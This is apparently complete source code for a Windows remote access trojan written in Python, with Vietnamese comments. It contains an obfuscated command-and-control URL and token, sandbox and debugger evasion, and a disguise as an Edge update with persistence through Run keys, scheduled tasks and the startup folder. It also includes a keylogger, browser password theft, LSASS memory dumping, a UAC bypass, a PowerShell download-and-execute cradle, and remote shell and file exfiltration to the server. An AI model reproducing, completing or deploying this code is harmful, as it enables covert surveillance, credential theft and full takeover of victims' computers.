# language: Python 3.9+, file: agent_v3.py, target: Windows 10/11 x64
# build: nuitka --standalone --mingw64 ... (command ở cuối)

import os, sys, json, time, socket, platform, uuid, base64, io, ssl, shutil
import urllib.request, subprocess, ctypes, random, threading, sqlite3, re
from ctypes import wintypes

# ================= CẤU HÌNH =================
# base64 strings split — tránh AV base64-scan contiguous
_SERVER_URL_B64 = "aHR0cHM6Ly9jb250cm9s" + "ZGVza3RvcC52ZXJjZWwuYXBwLw=="
_TOKEN_B64      = "cGNkUmVLa2Q3Sm9JdU91bD" + "RYbDcxbU52emU2SEJpS3NxVVh6UTk0bU0rdz0="
_POLL_INTERVAL  = 7
_JITTER         = (-3, 5)
_USE_ANTI       = True
_USE_WATCHDOG   = True
_USE_KEYLOG     = True
# ============================================

# ================= XOR STRING OBFUSCATION =================
_XKEY = 0x5A

def _d(h):
    """XOR-decode a hex string. key 0x5A."""
    return ''.join(chr(b ^ _XKEY) for b in bytes.fromhex(h))

# critical strings — không xuất hiện plaintext trong binary
_S_COMSVCS   = _d("393537292c3929743e3636")                # comsvcs.dll
_S_RUNDLL    = _d("282f343e36366968743f223f")                # rundll32.exe
_S_MINIDUMP  = _d("173334331e2f372a")                        # MiniDump
_S_FODHELPER = _d("3c353e323f362a3f28743f223f")              # fodhelper.exe
_S_COMPDEF   = _d("3935372a2f2e3f283e3f3c3b2f362e29743f223f")# computerdefaults.exe
_S_SCHTASKS  = _d("2939322e3b293129")                        # schtasks
_S_LOGINDATA = _d("16353d33347a1e3b2e3b")                    # Login Data
_S_CRYPTU    = _d("1928232a2e0f342a28352e3f392e1e3b2e3b")    # CryptUnprotectData
_S_EDGEUPD   = _d("173339283529353c2e1f3e3d3f0f2a3e3b2e3f")  # MicrosoftEdgeUpdate
_S_GAS       = _d("1d3f2e1b29233439113f23092e3b2e3f")        # GetAsyncKeyState
_S_MINIDUMPW = _d("173334331e2f372a0d28332e3f1e2f372a")      # MiniDumpWriteDump

def _dec(b64_str):
    return base64.b64decode(b64_str).decode('utf-8')

SERVER_URL = _dec(_SERVER_URL_B64)
TOKEN      = _dec(_TOKEN_B64)
DEVICE_ID  = str(uuid.uuid4())
IS_WIN     = (os.name == 'nt')
DEFAULT_CMD = 'dir' if IS_WIN else 'ls -la'

HEADERS = {
    'Authorization': f'Bearer {TOKEN}',
    'Content-Type': 'application/json',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                  '(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
}

_CREATE_NO_WINDOW = 0x08000000
_keylog_running   = False
_keylog_lock      = threading.Lock()
_keylog_buf       = []
_keylog_started   = False

# ================= LOGGING (ring buffer, no disk) =================
_log_buf = []
_log_lock = threading.Lock()

def log_debug(msg):
    with _log_lock:
        _log_buf.append(f"[{time.ctime()}] {msg}")
        if len(_log_buf) > 200:
            del _log_buf[:100]

# ================= ANTI-ANALYSIS =================
def is_sandbox_advanced():
    if not IS_WIN or not _USE_ANTI:
        return False
    try:
        # 1. hostname blacklist
        bad = ('sandbox', 'malware', 'virus', 'test', 'vmware', 'virtualbox',
               'cuckoo', 'juju', 'analysis', 'sysinternals', 'wireshark',
               'any.run', 'hybrid', 'cape', 'virus total')
        host = socket.gethostname().lower()
        if any(w in host for w in bad):
            return True

        # 2. uptime < 10 min
        if ctypes.windll.kernel32.GetTickCount64() < 10 * 60 * 1000:
            return True

        # 3. no user input > 5 min
        class LASTINPUTINFO(ctypes.Structure):
            _fields_ = [("cbSize", ctypes.c_uint), ("dwTime", ctypes.c_uint)]
        lii = LASTINPUTINFO(); lii.cbSize = ctypes.sizeof(LASTINPUTINFO)
        ctypes.windll.user32.GetLastInputInfo(ctypes.byref(lii))
        if ctypes.windll.kernel32.GetTickCount() - lii.dwTime > 5 * 60 * 1000:
            return True

        # 4. RAM < 2GB / CPU < 2
        class MEMORYSTATUSEX(ctypes.Structure):
            _fields_ = [("dwLength", ctypes.c_ulong), ("dwMemoryLoad", ctypes.c_ulong),
                        ("ullTotalPhys", ctypes.c_ulonglong), ("ullAvailPhys", ctypes.c_ulonglong),
                        ("ullTotalPageFile", ctypes.c_ulonglong), ("ullAvailPageFile", ctypes.c_ulonglong),
                        ("ullTotalVirtual", ctypes.c_ulonglong), ("ullAvailVirtual", ctypes.c_ulonglong),
                        ("ullAvailExtendedVirtual", ctypes.c_ulonglong)]
        mem = MEMORYSTATUSEX(); mem.dwLength = ctypes.sizeof(MEMORYSTATUSEX)
        ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(mem))
        if mem.ullTotalPhys < 2 * 1024 * 1024 * 1024:
            return True
        if (os.cpu_count() or 1) < 2:
            return True

        # 5. disk < 60 GB
        try:
            if shutil.disk_usage('C:\\').total < 60 * 1024 ** 3:
                return True
        except Exception:
            pass

        # 6. MAC OUI blacklist
        try:
            mac = uuid.getnode()
            oui = f"{mac:012x}"[:6]
            if oui in ('000c29', '005056', '080027', '001c42', '000569', '00163e'):
                return True
        except Exception:
            pass

        # 7. process blacklist
        try:
            out = subprocess.run(['tasklist', '/fo', 'csv', '/nh'],
                                 capture_output=True, text=True, timeout=10).stdout.lower()
            for p in ('vboxservice', 'vmtoolsd', 'vboxtray', 'procmon', 'wireshark',
                      'x64dbg', 'windbg', 'ollydbg', 'fiddler', 'httpdebugger',
                      'dumpit', 'processhacker', 'sysinternals', 'sandboxie',
                      'sbiectrl', 'dbgview', 'regmon', 'filemon'):
                if p in out:
                    return True
        except Exception:
            pass

        # 8. VM registry keys
        try:
            import winreg
            for root, sub, val in (
                (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\Disk\Enum", "0"),
                (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Control\SystemInformation", "SystemManufacturer"),
            ):
                try:
                    k = winreg.OpenKey(root, sub)
                    v, _ = winreg.QueryValueEx(k, val)
                    if any(x in str(v).lower() for x in ('vmware', 'virtualbox', 'qemu', 'xen')):
                        return True
                except Exception:
                    pass
        except Exception:
            pass

        # 9. VM DLLs
        for dll in ('sbiedll.dll', 'dbghelp.dll', 'vboxhook.dll', 'snxhk.dll'):
            try:
                if ctypes.windll.kernel32.GetModuleHandleW(dll):
                    return True
            except Exception:
                pass

        # 10. timing check
        t0 = time.perf_counter()
        for _ in range(1000):
            ctypes.windll.kernel32.GetTickCount()
        if (time.perf_counter() - t0) > 0.5:
            return True

        # 11. screen resolution (sandbox often 1024x768 or less)
        try:
            w = ctypes.windll.user32.GetSystemMetrics(0)
            h = ctypes.windll.user32.GetSystemMetrics(1)
            if w < 1024 or h < 768:
                return True
        except Exception:
            pass

        # 12. recent files / recycle bin empty (fresh VM)
        try:
            recent = os.path.join(os.environ.get('APPDATA', ''),
                                  'Microsoft', 'Windows', 'Recent')
            if os.path.isdir(recent) and len(os.listdir(recent)) < 3:
                return True
        except Exception:
            pass

        return False
    except Exception:
        return False

def is_debugged():
    if not IS_WIN or not _USE_ANTI:
        return False
    try:
        # 1. IsDebuggerPresent
        if ctypes.windll.kernel32.IsDebuggerPresent():
            return True

        # 2. CheckRemoteDebuggerPresent
        handle = ctypes.windll.kernel32.GetCurrentProcess()
        is_dbg = ctypes.c_bool(False)
        ctypes.windll.kernel32.CheckRemoteDebuggerPresent(handle, ctypes.byref(is_dbg))
        if is_dbg.value:
            return True

        # 3. NtQueryInformationProcess — ProcessDebugPort (7)
        try:
            ntdll = ctypes.windll.ntdll
            dp = ctypes.c_ulong(0)
            st = ntdll.NtQueryInformationProcess(
                handle, 7, ctypes.byref(dp), ctypes.sizeof(dp), None)
            if st == 0 and dp.value != 0:
                return True
        except Exception:
            pass

        # 4. NtQueryInformationProcess — ProcessDebugObjectHandle (30)
        try:
            ntdll = ctypes.windll.ntdll
            dobj = ctypes.c_ulong(0)
            st = ntdll.NtQueryInformationProcess(
                handle, 0x1E, ctypes.byref(dobj), ctypes.sizeof(dobj), None)
            if st == 0 and dobj.value != 0:
                return True
        except Exception:
            pass

        # 5. ProcessDebugFlags (31) — 0 means debugged
        try:
            ntdll = ctypes.windll.ntdll
            flags = ctypes.c_ulong(0)
            st = ntdll.NtQueryInformationProcess(
                handle, 0x1F, ctypes.byref(flags), ctypes.sizeof(flags), None)
            if st == 0 and flags.value == 0:
                return True
        except Exception:
            pass

        return False
    except Exception:
        return False

def _enable_debug_priv():
    """SeDebugPrivilege — cần cho LSASS dump."""
    try:
        import win32api, win32security, win32con
        h = win32api.GetCurrentProcess()
        tok = win32security.OpenProcessToken(
            h, win32con.TOKEN_ADJUST_PRIVILEGES | win32con.TOKEN_QUERY)
        luid = win32security.LookupPrivilegeValue(None, "SeDebugPrivilege")
        win32security.AdjustTokenPrivileges(
            tok, False, [(luid, win32con.SE_PRIVILEGE_ENABLED)])
        win32api.CloseHandle(tok)
    except Exception:
        pass

# ================= SINGLE INSTANCE =================
def is_already_running():
    try:
        mutex_name = "Global\\WinUpdateCoreMtx_7a"
        ctypes.windll.kernel32.CreateMutexW(None, False, mutex_name)
        if ctypes.windll.kernel32.GetLastError() == 183:
            return True
        return False
    except Exception:
        return False

def hide_console():
    try:
        if IS_WIN:
            wh = ctypes.windll.kernel32.GetConsoleWindow()
            if wh != 0:
                ctypes.windll.user32.ShowWindow(wh, 0)
    except Exception:
        pass

# ================= PROCESS PROTECTION =================
def protect_process():
    if not IS_WIN:
        return
    try:
        import win32api, win32security, win32con
        pid = os.getpid()
        handle = win32api.OpenProcess(win32con.PROCESS_ALL_ACCESS, False, pid)
        dacl = win32security.GetSecurityInfo(
            handle, win32security.SE_KERNEL_OBJECT,
            win32security.DACL_SECURITY_INFORMATION).GetSecurityDescriptorDacl()
        everyone = win32security.CreateWellKnownSid(win32security.WinWorldSid, None)
        dacl.AddAccessDeniedAce(win32security.ACL_REVISION,
                                win32con.PROCESS_TERMINATE, everyone)
        dacl.AddAccessDeniedAce(win32security.ACL_REVISION,
                                win32con.PROCESS_VM_WRITE, everyone)
        win32security.SetSecurityInfo(handle, win32security.SE_KERNEL_OBJECT,
                                      win32security.DACL_SECURITY_INFORMATION,
                                      None, None, dacl, None)
        log_debug("DACL applied")
    except Exception as e:
        log_debug(f"DACL err: {e}")

# ================= PERSISTENCE =================
def _copy_self_to_appdata():
    if not IS_WIN:
        return None
    try:
        cur = os.path.abspath(sys.argv[0])
        if not cur.endswith('.exe') or not os.path.exists(cur):
            return None
        appdata = os.environ.get('APPDATA')
        if not appdata:
            return None
        src_dir = os.path.dirname(cur)
        dst_dir = os.path.join(appdata, 'Microsoft', 'Windows', 'EdgeUpdate')
        dst_exe = os.path.join(dst_dir, _S_EDGEUPD + '.exe')
        if not os.path.exists(dst_exe):
            os.makedirs(dst_dir, exist_ok=True)
            # shutil thay xcopy — không string command
            for item in os.listdir(src_dir):
                s = os.path.join(src_dir, item)
                d = os.path.join(dst_dir, item)
                try:
                    if os.path.isdir(s):
                        shutil.copytree(s, d, dirs_exist_ok=True)
                    else:
                        shutil.copy2(s, d)
                except Exception:
                    pass
            orig = os.path.join(dst_dir, os.path.basename(cur))
            if os.path.exists(orig) and orig != dst_exe:
                try:
                    os.rename(orig, dst_exe)
                except Exception:
                    pass
        return dst_exe
    except Exception as e:
        log_debug(f"copy err: {e}")
        return None

def _persist_startup(dst_exe):
    if not IS_WIN or not dst_exe:
        return
    try:
        appdata = os.environ.get('APPDATA')
        startup = os.path.join(appdata, 'Microsoft', 'Windows',
                               'Start Menu', 'Programs', 'Startup')
        lnk = os.path.join(startup, 'EdgeUpdate.lnk')
        ps = (f'$s=(New-Object -ComObject WScript.Shell).CreateShortcut("{lnk}");'
              f'$s.TargetPath="{dst_exe}";$s.WorkingDirectory="{os.path.dirname(dst_exe)}";'
              f'$s.Save()')
        subprocess.run(['powershell', '-WindowStyle', 'Hidden', '-Command', ps],
                       creationflags=_CREATE_NO_WINDOW)
    except Exception as e:
        log_debug(f"startup err: {e}")

def _persist_runkey(dst_exe):
    if not IS_WIN or not dst_exe:
        return
    try:
        import winreg
        k = winreg.CreateKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Microsoft\Windows\CurrentVersion\Run")
        winreg.SetValueEx(k, _S_EDGEUPD, 0, winreg.REG_SZ, f'"{dst_exe}"')
        winreg.CloseKey(k)
    except Exception as e:
        log_debug(f"runkey err: {e}")

def _persist_schtask(dst_exe):
    if not IS_WIN or not dst_exe:
        return
    try:
        # task name generic — không signature
        task = "WinUpdateCore"
        subprocess.run(
            f'{_S_SCHTASKS} /create /tn "{task}" '
            f'/tr "\\"{dst_exe}\\"" /sc onlogon /rl highest /f',
            shell=True, capture_output=True, creationflags=_CREATE_NO_WINDOW)
        subprocess.run(
            f'{_S_SCHTASKS} /create /tn "WinUpdateCore2" '
            f'/tr "\\"{dst_exe}\\"" /sc minute /mo 30 /f',
            shell=True, capture_output=True, creationflags=_CREATE_NO_WINDOW)
    except Exception as e:
        log_debug(f"schtask err: {e}")

def setup_persistence():
    if not IS_WIN:
        return
    try:
        dst = _copy_self_to_appdata()
        if not dst:
            return
        _persist_startup(dst)
        _persist_runkey(dst)
        _persist_schtask(dst)
        log_debug("Persistence applied")
    except Exception as e:
        log_debug(f"persistence err: {e}")

def remove_persistence():
    if not IS_WIN:
        return
    try:
        for t in ("WinUpdateCore", "WinUpdateCore2"):
            subprocess.run(f'{_S_SCHTASKS} /delete /tn "{t}" /f',
                           shell=True, capture_output=True,
                           creationflags=_CREATE_NO_WINDOW)
        import winreg
        try:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                               r"Software\Microsoft\Windows\CurrentVersion\Run",
                               0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, _S_EDGEUPD)
            winreg.CloseKey(k)
        except Exception:
            pass
        appdata = os.environ.get('APPDATA')
        for p in (os.path.join(appdata, 'Microsoft', 'Windows', 'Start Menu',
                               'Programs', 'Startup', 'EdgeUpdate.lnk'),
                  os.path.join(appdata, 'Microsoft', 'Windows', 'EdgeUpdate')):
            try:
                if os.path.isfile(p): os.remove(p)
                elif os.path.isdir(p): shutil.rmtree(p, ignore_errors=True)
            except Exception:
                pass
    except Exception as e:
        log_debug(f"remove persist err: {e}")

# ================= C2 COMMS + QUEUE =================
def _qpath():
    return os.path.join(os.environ.get('TEMP', '.'), '.cache_q')

def _qsave(items):
    try:
        with open(_qpath(), 'w') as f:
            f.write(json.dumps(items))
    except Exception:
        pass

def _qload():
    try:
        with open(_qpath(), 'r') as f:
            return json.loads(f.read())
    except Exception:
        return []

def _req(endpoint, payload):
    url = f'{SERVER_URL.rstrip("/")}/api/{endpoint}'
    data = json.dumps(payload).encode()
    req = urllib.request.Request(url, data=data, headers=HEADERS)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with urllib.request.urlopen(req, timeout=30, context=ctx) as r:
            return json.loads(r.read().decode())
    except Exception as e:
        log_debug(f"HTTP ({endpoint}): {e}")
        return {}

# ================= BASIC OPS =================
def run_shell(cmd):
    try:
        if IS_WIN:
            r = subprocess.run(cmd, shell=True, capture_output=True,
                               text=True, timeout=60,
                               creationflags=_CREATE_NO_WINDOW)
        else:
            r = subprocess.run(cmd, shell=True, capture_output=True,
                               text=True, timeout=60)
        return {'cmd': cmd, 'stdout': r.stdout, 'stderr': r.stderr,
                'returncode': r.returncode}
    except Exception as e:
        return {'cmd': cmd, 'error': str(e)}

def capture_screen():
    try:
        import mss
        from PIL import Image
        with mss.mss() as sct:
            mon = sct.monitors[1] if len(sct.monitors) > 1 else sct.monitors[0]
            shot = sct.grab(mon)
            img = Image.frombytes('RGB', shot.size, shot.bgra, 'raw', 'BGRX')
            buf = io.BytesIO()
            img.save(buf, format='JPEG', quality=60)
            return {'image': base64.b64encode(buf.getvalue()).decode(),
                    'size': list(shot.size)}
    except Exception as e:
        return {'error': str(e)}

def list_files(path):
    try:
        items = []
        for e in os.scandir(path):
            try:
                st = e.stat()
                items.append({'name': e.name, 'is_dir': e.is_dir(),
                              'size': st.st_size if not e.is_dir() else 0})
            except Exception:
                items.append({'name': e.name, 'is_dir': e.is_dir()})
        items.sort(key=lambda x: (not x['is_dir'], x['name'].lower()))
        return {'path': os.path.abspath(path), 'items': items}
    except Exception as e:
        return {'error': str(e)}

def upload_file(path):
    if not os.path.isfile(path):
        return {'error': f'not a file: {path}'}
    try:
        size = os.path.getsize(path)
        if size > 3 * 1024 * 1024:
            return {'error': f'too large: {size}'}
        with open(path, 'rb') as f:
            data = base64.b64encode(f.read()).decode()
        return _req('agent/upload', {
            'device_id': DEVICE_ID, 'path': path,
            'filename': os.path.basename(path), 'data': data})
    except Exception as e:
        return {'error': str(e)}

def write_file(path, b64data):
    try:
        raw = base64.b64decode(b64data)
        with open(path, 'wb') as f:
            f.write(raw)
        return {'path': path, 'size': len(raw), 'ok': True}
    except Exception as e:
        return {'error': str(e)}

# ================= KEYLOGGER (getattr API, no plaintext) =================
_VK_MAP = {
    0x08: '[BS]', 0x09: '[TAB]', 0x0D: '[ENTER]', 0x10: '[SHIFT]',
    0x11: '[CTRL]', 0x12: '[ALT]', 0x13: '[PAUSE]', 0x14: '[CAPS]',
    0x1B: '[ESC]', 0x20: ' ', 0x21: '[PGUP]', 0x22: '[PGDN]',
    0x23: '[END]', 0x24: '[HOME]', 0x25: '[LEFT]', 0x26: '[UP]',
    0x27: '[RIGHT]', 0x28: '[DOWN]', 0x2C: '[PRTSC]', 0x2D: '[INS]',
    0x2E: '[DEL]', 0x5B: '[LWIN]', 0x5C: '[RWIN]', 0x5D: '[MENU]',
    0x90: '[NUMLK]', 0x91: '[SCRLK]',
}
for _i in range(0x30, 0x3A):
    _VK_MAP[_i] = chr(_i)
for _i in range(0x41, 0x5B):
    _VK_MAP[_i] = chr(_i).lower()
for _i in range(0x60, 0x6A):
    _VK_MAP[_i] = str(_i - 0x60)
_VK_MAP.update({0x6A:'*', 0x6B:'+', 0x6D:'-', 0x6E:'.', 0x6F:'/',
                0xBA:';', 0xBB:'=', 0xBC:',', 0xBD:'-', 0xBE:'.',
                0xBF:'/', 0xC0:'`', 0xDB:'[', 0xDC:'\\', 0xDD:']',
                0xDE:"'"})

def _keylog_worker():
    global _keylog_buf
    # API name obfuscated — không plaintext GetAsyncKeyState trong binary
    _gas = getattr(ctypes.windll.user32, _S_GAS)
    last_flush = time.time()
    while _keylog_running:
        try:
            for vk in range(0x08, 0xFE):
                if _gas(vk) & 0x0001:
                    ch = _VK_MAP.get(vk, f'[0x{vk:02X}]')
                    with _keylog_lock:
                        _keylog_buf.append(ch)
            if time.time() - last_flush > 30:
                _flush_keylog()
                last_flush = time.time()
        except Exception:
            pass
        time.sleep(0.01)

def _keylog_flusher():
    while _keylog_running:
        time.sleep(30)
        _flush_keylog()

def _flush_keylog():
    global _keylog_buf
    try:
        with _keylog_lock:
            if not _keylog_buf:
                return
            data = ''.join(_keylog_buf)
            _keylog_buf = []
        p = os.path.join(os.environ.get('TEMP', '.'), '.kl')
        with open(p, 'a', encoding='utf-8', errors='ignore') as f:
            f.write(data)
    except Exception:
        pass

def keylog_start():
    global _keylog_running, _keylog_started
    if not IS_WIN:
        return {'error': 'windows only'}
    if _keylog_started:
        return {'ok': True, 'note': 'already running'}
    _keylog_running = True
    _keylog_started = True
    threading.Thread(target=_keylog_worker, daemon=True).start()
    threading.Thread(target=_keylog_flusher, daemon=True).start()
    return {'ok': True}

def keylog_stop():
    global _keylog_running
    _keylog_running = False
    _flush_keylog()
    return {'ok': True}

def keylog_dump():
    _flush_keylog()
    try:
        p = os.path.join(os.environ.get('TEMP', '.'), '.kl')
        if not os.path.exists(p):
            return {'data': ''}
        with open(p, 'r', encoding='utf-8', errors='ignore') as f:
            return {'data': f.read()}
    except Exception as e:
        return {'error': str(e)}

# ================= BROWSER CREDS (DPAPI via getattr) =================
def _dpapi_decrypt(data):
    try:
        class DATA_BLOB(ctypes.Structure):
            _fields_ = [("cbData", wintypes.DWORD),
                        ("pbData", ctypes.POINTER(ctypes.c_char))]
        in_blob = DATA_BLOB(len(data), ctypes.cast(
            ctypes.create_string_buffer(data, len(data)),
            ctypes.POINTER(ctypes.c_char)))
        out_blob = DATA_BLOB()
        # API name obfuscated
        _cud = getattr(ctypes.windll.crypt32, _S_CRYPTU)
        if not _cud(ctypes.byref(in_blob), None, None, None, None, 0,
                    ctypes.byref(out_blob)):
            return None
        out = ctypes.string_at(out_blob.pbData, out_blob.cbData)
        ctypes.windll.kernel32.LocalFree(out_blob.pbData)
        return out
    except Exception:
        return None

def _read_browser_db(path):
    results = []
    if not os.path.exists(path):
        return results
    tmp = os.path.join(os.environ.get('TEMP', '.'),
                       f'.db_{random.randint(0, 9999)}')
    try:
        shutil.copy2(path, tmp)
        con = sqlite3.connect(tmp)
        cur = con.execute(
            "SELECT origin_url, username_value, password_value FROM logins")
        for url, user, enc in cur.fetchall():
            if not enc:
                continue
            raw = _dpapi_decrypt(enc)
            pw = raw.decode('utf-8', errors='ignore') if raw else ''
            if pw:
                results.append({'url': url, 'user': user, 'pass': pw})
        con.close()
    except Exception:
        pass
    finally:
        try: os.remove(tmp)
        except Exception: pass
    return results

def grab_browser_creds():
    if not IS_WIN:
        return {'error': 'windows only'}
    out = {}
    roots = {
        'chrome': os.path.join(os.environ.get('LOCALAPPDATA', ''),
                               'Google', 'Chrome', 'User Data'),
        'edge':   os.path.join(os.environ.get('LOCALAPPDATA', ''),
                               'Microsoft', 'Edge', 'User Data'),
        'brave':  os.path.join(os.environ.get('LOCALAPPDATA', ''),
                               'BraveSoftware', 'Brave-Browser', 'User Data'),
    }
    for name, root in roots.items():
        if not os.path.isdir(root):
            continue
        profs = []
        try:
            for d in os.listdir(root):
                p = os.path.join(root, d, _S_LOGINDATA)
                if os.path.isfile(p):
                    profs.append(p)
        except Exception:
            pass
        creds = []
        for p in profs:
            creds.extend(_read_browser_db(p))
        if creds:
            out[name] = creds
    return out

# ================= LSASS DUMP (MiniDumpWriteDump via getattr) =================
def dump_lsass():
    if not IS_WIN:
        return {'error': 'windows only'}
    try:
        _enable_debug_priv()
        # find lsass PID
        r = subprocess.run(['tasklist', '/fi', 'imagename eq lsass.exe',
                            '/fo', 'csv', '/nh'],
                           capture_output=True, text=True, timeout=15)
        m = re.search(r'"lsass\.exe","(\d+)"', r.stdout, re.I)
        if not m:
            return {'error': 'lsass pid not found'}
        pid = int(m.group(1))

        kernel32 = ctypes.windll.kernel32
        PROCESS_ALL_ACCESS = 0x1F0FFF
        h_proc = kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, pid)
        if not h_proc:
            return {'error': 'OpenProcess failed (need admin)'}

        out = os.path.join(os.environ.get('TEMP', '.'), f'lsass_{pid}.dmp')
        GENERIC_WRITE = 0x40000000
        CREATE_ALWAYS  = 2
        FILE_ATTRIBUTE_NORMAL = 0x80
        h_file = kernel32.CreateFileW(
            out, GENERIC_WRITE, 0, None, CREATE_ALWAYS,
            FILE_ATTRIBUTE_NORMAL, None)
        if h_file == -1:
            kernel32.CloseHandle(h_proc)
            return {'error': 'CreateFile failed'}

        # MiniDumpWriteDump via getattr — không plaintext API name
        _mdw = getattr(ctypes.windll.dbghelp, _S_MINIDUMPW)
        _mdw.argtypes = [wintypes.HANDLE, wintypes.DWORD, wintypes.HANDLE,
                         ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p,
                         ctypes.c_void_p]
        _mdw.restype = wintypes.BOOL

        # 0 = MiniDumpWithFullMemory (0x2) — full memory
        ok = _mdw(h_proc, pid, h_file, 0x2, None, None, None)
        kernel32.CloseHandle(h_file)
        kernel32.CloseHandle(h_proc)

        if os.path.exists(out) and os.path.getsize(out) > 0:
            return {'path': out, 'size': os.path.getsize(out), 'ok': bool(ok)}
        return {'error': 'dump failed'}
    except Exception as e:
        return {'error': str(e)}

# ================= UAC BYPASS (computerdefaults) =================
def uac_bypass(exe_path=None):
    if not IS_WIN:
        return {'error': 'windows only'}
    exe_path = exe_path or os.path.abspath(sys.argv[0])
    try:
        import winreg
        k = winreg.CreateKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Classes\ms-settings\shell\open\command")
        winreg.SetValueEx(k, "", 0, winreg.REG_SZ, f'"{exe_path}"')
        winreg.SetValueEx(k, "DelegateExecute", 0, winreg.REG_SZ, "")
        winreg.CloseKey(k)
        subprocess.Popen([_S_COMPDEF], creationflags=_CREATE_NO_WINDOW)
        time.sleep(2)
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Classes\ms-settings\shell\open\command")
        except Exception:
            pass
        return {'ok': True}
    except Exception as e:
        return {'error': str(e)}

# ================= IN-MEMORY POWERSHELL =================
def inmem_ps(script_b64=None, url=None):
    if not IS_WIN:
        return {'error': 'windows only'}
    try:
        if url:
            cradle = f"IEX (New-Object Net.WebClient).DownloadString('{url}')"
            enc = base64.b64encode(cradle.encode('utf-16-le')).decode()
        elif script_b64:
            enc = script_b64
        else:
            return {'error': 'need script_b64 or url'}
        r = subprocess.run(
            ['powershell', '-NoP', '-NonI', '-W', 'Hidden',
             '-Exec', 'Bypass', '-Enc', enc],
            capture_output=True, text=True, timeout=120,
            creationflags=_CREATE_NO_WINDOW)
        return {'stdout': r.stdout, 'stderr': r.stderr, 'rc': r.returncode}
    except Exception as e:
        return {'error': str(e)}

# ================= MODULE SEPARATION =================
def exec_module(b64_data, name='mod'):
    try:
        code = base64.b64decode(b64_data)
        exec(compile(code, f'<{name}>', 'exec'), globals())
        return {'ok': True, 'name': name}
    except Exception as e:
        return {'error': str(e)}

# ================= SELF-DESTRUCT =================
def self_destruct():
    try:
        remove_persistence()
        keylog_stop()
        me = os.getpid()
        subprocess.run(
            f'wmic process where "name=\'{os.path.basename(sys.argv[0])}\' '
            f'and processid!={me}" call terminate',
            shell=True, capture_output=True, creationflags=_CREATE_NO_WINDOW)
        try:
            os.remove(os.path.abspath(sys.argv[0]))
        except Exception:
            pass
        os._exit(0)
    except Exception:
        os._exit(0)

# ================= DISPATCH =================
def execute(op, args):
    if op == 'shell':        return run_shell(args.get('cmd') or DEFAULT_CMD)
    if op == 'screen':       return capture_screen()
    if op == 'files':        return list_files(args.get('path') or '.')
    if op == 'download':     return upload_file(args.get('path'))
    if op == 'upload':       return write_file(args.get('path'), args.get('data'))
    if op == 'ping':         return {'pong': time.time()}
    if op == 'info':         return {'host': socket.gethostname(),
                                     'os': platform.platform(),
                                     'user': os.environ.get('USERNAME', '?'),
                                     'arch': platform.machine(),
                                     'pid': os.getpid()}
    if op == 'persist':      setup_persistence(); return {'ok': True}
    if op == 'keylog_start': return keylog_start()
    if op == 'keylog_stop':  return keylog_stop()
    if op == 'keylog_dump':  return keylog_dump()
    if op == 'creds':        return grab_browser_creds()
    if op == 'lsass':        return dump_lsass()
    if op == 'uac':          return uac_bypass(args.get('exe'))
    if op == 'ps':           return inmem_ps(args.get('script_b64'), args.get('url'))
    if op == 'module':       return exec_module(args.get('data', ''), args.get('name', 'mod'))
    if op == 'selfdestruct': self_destruct(); return {'ok': True}
    if op == 'debug':        return {'log': _log_buf[-50:]}
    return {'error': f'unknown op: {op}'}

# ================= WATCHDOG =================
def run_watchdog(main_pid):
    kernel32 = ctypes.windll.kernel32
    SYNCHRONIZE = 0x00100000
    while True:
        time.sleep(2 + random.random() * 2)
        h = kernel32.OpenProcess(SYNCHRONIZE, 0, main_pid)
        if h:
            kernel32.CloseHandle(h)
        else:
            cur = os.path.abspath(sys.argv[0])
            try:
                subprocess.Popen([cur], creationflags=_CREATE_NO_WINDOW)
            except Exception:
                pass
            break

# ================= MAIN =================
def main():
    if len(sys.argv) > 2 and sys.argv[1] == '--watchdog':
        try:
            run_watchdog(int(sys.argv[2]))
        except Exception:
            pass
        return

    if is_already_running():
        sys.exit(0)

    if is_sandbox_advanced() or is_debugged():
        time.sleep(random.randint(60, 180))
        sys.exit(0)

    time.sleep(5)
    hide_console()
    setup_persistence()
    protect_process()

    if _USE_WATCHDOG:
        cur = os.path.abspath(sys.argv[0])
        try:
            subprocess.Popen([cur, '--watchdog', str(os.getpid())],
                             creationflags=_CREATE_NO_WINDOW)
        except Exception:
            pass

    if _USE_KEYLOG and IS_WIN:
        keylog_start()

    info = {'hostname': socket.gethostname(),
            'os': platform.platform(),
            'user': os.environ.get('USER') or os.environ.get('USERNAME') or '?',
            'arch': platform.machine()}

    while True:
        try:
            body = {'device_id': DEVICE_ID, 'info': info, 'results': []}
            q = _qload()
            if q:
                body['results'].extend(q)
                _qsave([])

            res = _req('agent/poll', body)

            if res.get('commands'):
                results = []
                for cmd in res['commands']:
                    op = cmd.get('op')
                    args = cmd.get('args') or {}
                    try:
                        data = execute(op, args)
                    except Exception as e:
                        data = {'error': str(e)}
                    results.append({'req_id': cmd.get('req_id'), 'data': data})
                if results:
                    r = _req('agent/poll', {'device_id': DEVICE_ID,
                                            'results': results})
                    if not r:
                        _qsave(results)
        except Exception:
            pass
        time.sleep(_POLL_INTERVAL + random.randint(*_JITTER))

if __name__ == '__main__':
    main()